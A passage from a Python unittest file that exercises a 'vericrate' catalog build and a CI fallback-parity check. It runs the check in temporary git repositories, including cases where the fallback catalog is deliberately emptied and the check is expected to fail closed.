            base_rec = _make_valid_registry_record(slug="baseline-main-spec")
            _write_record(repo / "registry" / "baseline-main-spec.json", base_rec)
            base_out = t / "base-out"
            base_cat = build_catalog(repo, out_dir=base_out, schema_path=repo / "schemas" / "verified-item.schema.json")
            self.assertTrue(base_cat["ok"], base_cat)
            fb_bytes = (base_out / "catalog.json").read_bytes()
            (repo / "packages" / "mcp" / "catalog.fallback.json").write_bytes(fb_bytes)
            (repo / "plugins" / "vericrate" / "scripts" / "catalog.fallback.json").write_bytes(fb_bytes)
            self.assertEqual(vc_audit.check_mcp_fallback_parity(repo)["status"], "PASS")

            # External contributor PR adds 1 /registry record AND 1 community /library pack (with SKILL.md frontmatter
            # and --self-test-only verify.py) WITHOUT touching catalog.fallback.json
            extra_rec = _make_valid_registry_record(slug="community-nplus1-spec")
            _write_record(repo / "registry" / "community-nplus1-spec.json", extra_rec)

            pack_dir = repo / "packs" / "community-frontmatter-pack"
            (pack_dir / "examples").mkdir(parents=True)
            (pack_dir / "SKILL.md").write_text(
                "---\nname: community-frontmatter-pack\ndescription: Community pack with YAML frontmatter.\n---\n"
                "# Community Pack\nRun `python verify.py --self-test`.\n",
                encoding="utf-8",
            )
            (pack_dir / "verify.py").write_text(
                "import json, sys\n"
                "if '--self-test' in sys.argv:\n"
                "    print(json.dumps({'ok': True, 'passed': 1, 'failed': 0}))\n"
                "    sys.exit(0)\n"
                "sys.exit(2)\n",
                encoding="utf-8",
            )
            (pack_dir / "examples" / "pass_basic.json").write_text('{"ok": true}\n', encoding="utf-8")
            (pack_dir / "examples" / "fail_basic.json").write_text('{"ok": false}\n', encoding="utf-8")
            pack_manifest = {
                "schema_version": "1.0",
                "id": "community-frontmatter-pack",
                "kind": "pack",
                "track": "technical-verification",
                "title": "Community Frontmatter Pack",
                "summary": "Community contributed pack verifying N+1 PR boundaries with optional frontmatter.",
                "languages": ["en"],
                "version": "1.0.0",
                "author": {"name": "Community Contributor", "handle": "community-dev"},
                "license": "MIT",
                "bundle_sha256": "0" * 64,
                "pricing": {"mode": "free", "price_usd": 0},
                "permissions": {
                    "network": "none",
                    "shell": "sandboxed-verifier-only",
                    "filesystem": "read-only",
                    "secrets_access": False,
                },
                "targets": ["claude", "cursor", "codex", "antigravity", "mcp"],
                "verification": {
                    "tier_reached": 1,
                    "verified_at": "2026-12-27T00:00:00Z",
                    "engine_version": "vericrate-cli/0.3.4",
                    "checks": {"safety_gate": "pass", "schema_valid": "pass", "verifier_tests": "pass"},
                },
                "public_spec": {
                    "problem": "Demonstrates clean community pack submission without breaking seed-only checks.",
                    "failure_modes_prevented": ["False PR rejection on valid community packs"],
                    "install_command": "vericrate add community-frontmatter-pack --target claude",
                },
                "payload": {
                    "gated": False,
                    "entrypoint": "SKILL.md",
                    "files": ["SKILL.md", "verify.py", "examples/pass_basic.json", "examples/fail_basic.json"],
                },
                "tags": ["verification"],
            }
            (pack_dir / "vericrate.json").write_text(json.dumps(pack_manifest, indent=2) + "\n", encoding="utf-8")
            pack_manifest["bundle_sha256"] = compute_bundle_sha256(pack_dir)[0]
            (pack_dir / "vericrate.json").write_text(json.dumps(pack_manifest, indent=2) + "\n", encoding="utf-8")

            # 1. check_pack passes on the community pack (frontmatter + --self-test-only verify.py)
            cp = check_pack(pack_dir)
            self.assertTrue(cp["ok"], cp)

            # 2. Temporary build-catalog validates all N+1 items cleanly (2 registry + 1 pack = 3)
            pr_out = t / "pr-out"
            pr_cat = build_catalog(repo, out_dir=pr_out, schema_path=repo / "schemas" / "verified-item.schema.json")
            self.assertTrue(pr_cat["ok"], pr_cat)
            fresh_doc = json.loads((pr_out / "catalog.json").read_text(encoding="utf-8"))
            self.assertEqual(fresh_doc["counts"]["registry"], 2)
            self.assertEqual(fresh_doc["counts"]["library"], 1)
            self.assertEqual(fresh_doc["counts"]["total"], 3)

            # 3. Dual fallback byte parity & antigravity plugin checks remain PASS
            self.assertEqual(vc_audit.check_antigravity_plugin_parity(repo)["status"], "PASS")

            # 4. Strict main check_mcp_fallback_parity reports ONLY pure sync `diffs` (zero integrity `errors`),
            #    preserving strict enforcement on push:main while letting pull_request distinguish sync drift vs real errors
            fb_res = vc_audit.check_mcp_fallback_parity(repo)
            self.assertEqual(fb_res["status"], "FAIL")
            self.assertIn("diffs", fb_res.get("details") or {})
            self.assertNotIn("errors", fb_res.get("details") or {})

            # 5. Execute the exact ci.yml catalog parity Python script inside real temporary git repos
            #    across PR merge, PR poisoned fallback, non-merge multi-commit poisoned fallback,
            #    advanced main + untouched PR merge, push:main unsynced, and missing PR_BASE_SHA.
            import re as _re

            ci_text = (ROOT / ".github" / "workflows" / "ci.yml").read_text(encoding="utf-8")
            self.assertIn("GITHUB_EVENT_NAME", ci_text)
            self.assertIn("pull_request", ci_text)
            self.assertIn("--sync-fallbacks", ci_text)
            self.assertIn("HEAD^2", ci_text)
            self.assertIn("PR_HEAD_SHA", ci_text)
            m_ci = _re.search(
                r"Build static catalog & verify MCP fallback catalog semantic parity.*?python - <<'PY'\n(.*?)\n          PY",
                ci_text,
                _re.DOTALL,
            )
            self.assertIsNotNone(m_ci, "Could not extract catalog parity Python script from ci.yml")
            assert m_ci is not None
            ci_py_script = "\n".join(
                line[10:] if line.startswith("          ") else line
                for line in m_ci.group(1).splitlines()
            ).replace('Path("/tmp/vericrate-ci-catalog")', 'Path(os.environ["CI_OUT_DIR"])')

            def _git(cwd: Path, *args: str) -> str:
                r = subprocess.run(["git", *args], cwd=cwd, capture_output=True, text=True, check=True)
                return r.stdout.strip()

            def _init_git_fixture(dest: Path) -> str:
                shutil.copytree(ROOT / "schemas", dest / "schemas")
                (dest / "registry").mkdir()
                (dest / "packs").mkdir()
                (dest / "packages" / "mcp").mkdir(parents=True)
                (dest / "plugins" / "vericrate" / "scripts").mkdir(parents=True)
                (dest / "README.md").write_text("# Demo\n", encoding="utf-8")
                _write_record(dest / "registry" / "base-spec.json", _make_valid_registry_record(slug="base-spec"))
                init_out = dest.parent / "init-out"
                built = build_catalog(dest, out_dir=init_out, schema_path=dest / "schemas" / "verified-item.schema.json")
                self.assertTrue(built["ok"], built)
                fb = (init_out / "catalog.json").read_bytes()
                (dest / "packages" / "mcp" / "catalog.fallback.json").write_bytes(fb)
                (dest / "plugins" / "vericrate" / "scripts" / "catalog.fallback.json").write_bytes(fb)
                _git(dest, "init", "-b", "main")
                _git(dest, "config", "user.email", "test@example.com")
                _git(dest, "config", "user.name", "Test")
                _git(dest, "add", ".")
                _git(dest, "commit", "-m", "init main")
                return _git(dest, "rev-parse", "HEAD")

            def _run_ci_parity(
                cwd: Path, event_name: str, pr_base_sha: str, pr_head_sha: str, tag: str
            ) -> subprocess.CompletedProcess[str]:
                out_dir = cwd.parent / f"ci-out-{tag}"
                built = build_catalog(cwd, out_dir=out_dir, schema_path=cwd / "schemas" / "verified-item.schema.json")
                self.assertTrue(built["ok"], built)
                env = dict(os.environ)
                env["PYTHONPATH"] = str(CLI_DIR)
                env["GITHUB_EVENT_NAME"] = event_name
                env["PR_BASE_SHA"] = pr_base_sha
                env["PR_HEAD_SHA"] = pr_head_sha
                env["CI_OUT_DIR"] = str(out_dir)
                return subprocess.run([sys.executable, "-c", ci_py_script], cwd=cwd, env=env, capture_output=True, text=True)

            # 5a. PR merge commit, untouched fallbacks -> PASS with ::notice:: referencing --sync-fallbacks
            with tempfile.TemporaryDirectory() as gtmp:
                grepo = Path(gtmp) / "repo"
                bsha = _init_git_fixture(grepo)
                _git(grepo, "checkout", "-b", "pr-a")
                _write_record(grepo / "registry" / "ext-spec.json", _make_valid_registry_record(slug="ext-spec"))
                _git(grepo, "add", ".")
                _git(grepo, "commit", "-m", "add ext-spec")
                phead = _git(grepo, "rev-parse", "HEAD")
                _git(grepo, "checkout", "main")
                _git(grepo, "merge", "--no-ff", phead, "-m", "Merge PR A")
                p_a = _run_ci_parity(grepo, "pull_request", bsha, phead, "a")
                self.assertEqual(p_a.returncode, 0, p_a.stderr)
                self.assertIn("::notice::", p_a.stdout)
                self.assertIn("--sync-fallbacks", p_a.stdout)

            # 5b. PR merge commit, poisoned fallbacks -> FAIL CLOSED
            with tempfile.TemporaryDirectory() as gtmp:
                grepo = Path(gtmp) / "repo"
                bsha = _init_git_fixture(grepo)
                _git(grepo, "checkout", "-b", "pr-b")
                _write_record(grepo / "registry" / "ext-spec.json", _make_valid_registry_record(slug="ext-spec"))
                pfb = json.loads((grepo / "packages" / "mcp" / "catalog.fallback.json").read_text(encoding="utf-8"))
                pfb["items"] = []
                pfb["counts"] = {"registry": 0, "library": 0, "total": 0}
                poisoned = (json.dumps(pfb, indent=2) + "\n").encode("utf-8")
                (grepo / "packages" / "mcp" / "catalog.fallback.json").write_bytes(poisoned)
                (grepo / "plugins" / "vericrate" / "scripts" / "catalog.fallback.json").write_bytes(poisoned)
                _git(grepo, "add", ".")
                _git(grepo, "commit", "-m", "poison fallback")
                phead = _git(grepo, "rev-parse", "HEAD")
                _git(grepo, "checkout", "main")
                _git(grepo, "merge", "--no-ff", phead, "-m", "Merge PR B")
                p_b = _run_ci_parity(grepo, "pull_request", bsha, phead, "b")
                self.assertNotEqual(p_b.returncode, 0, f"Poisoned PR merge must fail closed: {p_b.stdout}")

            # 5c. Non-merge 2-commit PR checkout where Commit 1 poisons fallback and Commit 2 edits README -> FAIL CLOSED
            with tempfile.TemporaryDirectory() as gtmp:
                grepo = Path(gtmp) / "repo"
                bsha = _init_git_fixture(grepo)
                _git(grepo, "checkout", "-b", "pr-c")
                pfb = json.loads((grepo / "packages" / "mcp" / "catalog.fallback.json").read_text(encoding="utf-8"))
                pfb["items"] = []
                pfb["counts"] = {"registry": 0, "library": 0, "total": 0}
                poisoned = (json.dumps(pfb, indent=2) + "\n").encode("utf-8")
                (grepo / "packages" / "mcp" / "catalog.fallback.json").write_bytes(poisoned)
                (grepo / "plugins" / "vericrate" / "scripts" / "catalog.fallback.json").write_bytes(poisoned)
                _git(grepo, "add", ".")
                _git(grepo, "commit", "-m", "commit 1: poison fallback")
                (grepo / "README.md").write_text("# Demo updated\n", encoding="utf-8")
                _git(grepo, "add", ".")
                _git(grepo, "commit", "-m", "commit 2: harmless readme")
                phead = _git(grepo, "rev-parse", "HEAD")
                p_c = _run_ci_parity(grepo, "pull_request", bsha, phead, "c")
                self.assertNotEqual(p_c.returncode, 0, f"Multi-commit non-merge poisoned PR must fail closed: {p_c.stdout}")

            # 5d. Main advances & refreshes fallbacks after PR branched; PR untouched fallbacks -> PASS with ::notice::
            with tempfile.TemporaryDirectory() as gtmp:
                grepo = Path(gtmp) / "repo"
                bsha = _init_git_fixture(grepo)
                _git(grepo, "checkout", "-b", "pr-d")
                _write_record(grepo / "registry" / "pr-d-spec.json", _make_valid_registry_record(slug="pr-d-spec"))
                _git(grepo, "add", ".")
                _git(grepo, "commit", "-m", "pr-d add spec")
                phead = _git(grepo, "rev-parse", "HEAD")
                _git(grepo, "checkout", "main")
                _write_record(grepo / "registry" / "main-adv-spec.json", _make_valid_registry_record(slug="main-adv-spec"))
                adv_out = Path(gtmp) / "adv-out"
                build_catalog(grepo, out_dir=adv_out, schema_path=grepo / "schemas" / "verified-item.schema.json")
                fb2 = (adv_out / "catalog.json").read_bytes()
                (grepo / "packages" / "mcp" / "catalog.fallback.json").write_bytes(fb2)
                (grepo / "plugins" / "vericrate" / "scripts" / "catalog.fallback.json").write_bytes(fb2)
                _git(grepo, "add", ".")
                _git(grepo, "commit", "-m", "main advances and refreshes fallback")
                _git(grepo, "merge", "--no-ff", phead, "-m", "Merge PR D onto advanced main")
                p_d = _run_ci_parity(grepo, "pull_request", bsha, phead, "d")
                self.assertEqual(p_d.returncode, 0, p_d.stderr)
                self.assertIn("::notice::", p_d.stdout)

            # 5e. push:main unsynced -> FAIL CLOSED, and non-merge PR without PR_BASE_SHA -> FAIL CLOSED
            with tempfile.TemporaryDirectory() as gtmp:
                grepo = Path(gtmp) / "repo"
                _init_git_fixture(grepo)
                _write_record(grepo / "registry" / "ext-spec.json", _make_valid_registry_record(slug="ext-spec"))
                _git(grepo, "add", ".")
                _git(grepo, "commit", "-m", "unsynced commit")
                phead = _git(grepo, "rev-parse", "HEAD")
                p_e = _run_ci_parity(grepo, "push", "", "", "e")
                self.assertNotEqual(p_e.returncode, 0, "push:main unsynced must fail closed")
                p_f = _run_ci_parity(grepo, "pull_request", "", phead, "f")
                self.assertNotEqual(p_f.returncode, 0, "non-merge PR without PR_BASE_SHA must fail closed")

            # 5f. Non-merge checkout whose tip commit IS a contributor merge commit (Commit 1 poisons fallbacks,
            #     main advances on README, Commit 2 merges main keeping poisoned fallbacks -> HEAD^2 != PR_HEAD_SHA -> FAIL CLOSED!)
            with tempfile.TemporaryDirectory() as gtmp:
                grepo = Path(gtmp) / "repo"
                bsha = _init_git_fixture(grepo)
                _git(grepo, "checkout", "-b", "pr-merge-tip")
                pfb = json.loads((grepo / "packages" / "mcp" / "catalog.fallback.json").read_text(encoding="utf-8"))
                pfb["items"] = []
                pfb["counts"] = {"registry": 0, "library": 0, "total": 0}
                poisoned = (json.dumps(pfb, indent=2) + "\n").encode("utf-8")
                (grepo / "packages" / "mcp" / "catalog.fallback.json").write_bytes(poisoned)
                (grepo / "plugins" / "vericrate" / "scripts" / "catalog.fallback.json").write_bytes(poisoned)
                _git(grepo, "add", ".")
                _git(grepo, "commit", "-m", "commit 1: poison fallback")
                _git(grepo, "checkout", "main")
                (grepo / "README.md").write_text("# Main advanced\n", encoding="utf-8")
                _git(grepo, "add", ".")
                _git(grepo, "commit", "-m", "main updates readme")
                main_tip = _git(grepo, "rev-parse", "HEAD")
                _git(grepo, "checkout", "pr-merge-tip")
                _git(grepo, "merge", "--no-ff", "main", "-m", "commit 2: contributor merges main keeping poisoned fallbacks")
                phead = _git(grepo, "rev-parse", "HEAD")
                # HEAD^2 == main_tip != phead, so [HEAD^1, HEAD] MUST NOT be used; falls back to PR_BASE_SHA...HEAD and FAILS CLOSED!
                p_g1 = _run_ci_parity(grepo, "pull_request", bsha, phead, "g1")
                self.assertNotEqual(p_g1.returncode, 0, f"Contributor merge tip with poisoned fallback (base=M0) must fail closed: {p_g1.stdout}")
                p_g2 = _run_ci_parity(grepo, "pull_request", main_tip, phead, "g2")
                self.assertNotEqual(p_g2.returncode, 0, f"Contributor merge tip with poisoned fallback (base=M1) must fail closed: {p_g2.stdout}")
                # Missing both PR_HEAD_SHA and PR_BASE_SHA on a merge commit MUST also fail closed
                p_g3 = _run_ci_parity(grepo, "pull_request", "", "", "g3")
                self.assertNotEqual(p_g3.returncode, 0, f"Merge commit with empty PR_HEAD_SHA/PR_BASE_SHA must fail closed: {p_g3.stdout}")


if __name__ == "__main__":
    unittest.main()
